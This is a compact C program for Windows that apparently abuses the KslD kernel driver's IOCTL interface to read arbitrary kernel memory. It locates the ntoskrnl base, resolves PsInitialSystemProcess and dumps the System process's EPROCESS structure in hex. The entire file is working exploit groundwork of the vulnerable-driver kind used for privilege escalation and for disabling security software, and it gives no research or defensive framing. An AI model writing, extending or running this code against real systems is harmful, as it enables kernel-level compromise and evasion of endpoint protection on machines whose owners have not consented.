#include <windows.h>
#include <psapi.h>
#include <stdio.h>
#pragma comment(lib,"advapi32.lib")
#pragma comment(lib,"psapi.lib")
#define KSLD_IOCTL 0x222044
static HANDLE g_dev;
static int mc(unsigned long long a,void*b,unsigned long s,int p){
    struct{unsigned long c,r;unsigned long long a,s;unsigned long d,p;}in={0x0C,0,a,s,p?1u:2u,0};
    unsigned long os=s<4096?4096:s+256;unsigned char*o=(unsigned char*)malloc(os);
    if(!o)return 0;memset(o,0,os);unsigned long ret=0;
    int ok=DeviceIoControl(g_dev,KSLD_IOCTL,&in,32,o,os,&ret,NULL);
    if(ok&&ret>=s)memcpy(b,o,s);else ok=0;free(o);return ok;
}
int main(void){
    g_dev=CreateFileW(L"\\\\.\\KslD",GENERIC_READ|GENERIC_WRITE,FILE_SHARE_READ|FILE_SHARE_WRITE,NULL,OPEN_EXISTING,0,NULL);
    if(g_dev==INVALID_HANDLE_VALUE){printf("No KslD\n");return 1;}
    unsigned long long kb=0;
    {LPVOID d[1024];DWORD n;EnumDeviceDrivers(d,sizeof(d),&n);
    for(DWORD i=0;i<n/sizeof(LPVOID);i++){char nm[256];GetDeviceDriverBaseNameA(d[i],nm,256);
    if(!_stricmp(nm,"ntoskrnl.exe")){kb=(unsigned long long)d[i];break;}}}
    HMODULE u=LoadLibraryExA("ntoskrnl.exe",NULL,DONT_RESOLVE_DLL_REFERENCES);
    FARPROC p=GetProcAddress(u,"PsInitialSystemProcess");
    unsigned long long se=0;mc(kb+((unsigned long long)p-(unsigned long long)u),&se,8,0);
    FreeLibrary(u);
    printf("sysEproc=0x%llX\n",se);
    /* Dump 0x600 bytes */
    unsigned char buf[0x600];
    if(mc(se,buf,0x600,0)){
        for(int r=0;r<0x600;r+=16){
            printf("+%03X:",r);
            for(int c=0;c<16;c++) printf(" %02X",buf[r+c]);
            /* Show as string if printable */
            printf("  ");
            for(int c=0;c<16;c++){
                unsigned char ch=buf[r+c];
                printf("%c",(ch>=0x20&&ch<0x7F)?ch:'.');
            }
            printf("\n");
        }
    }
    CloseHandle(g_dev);return 0;
}
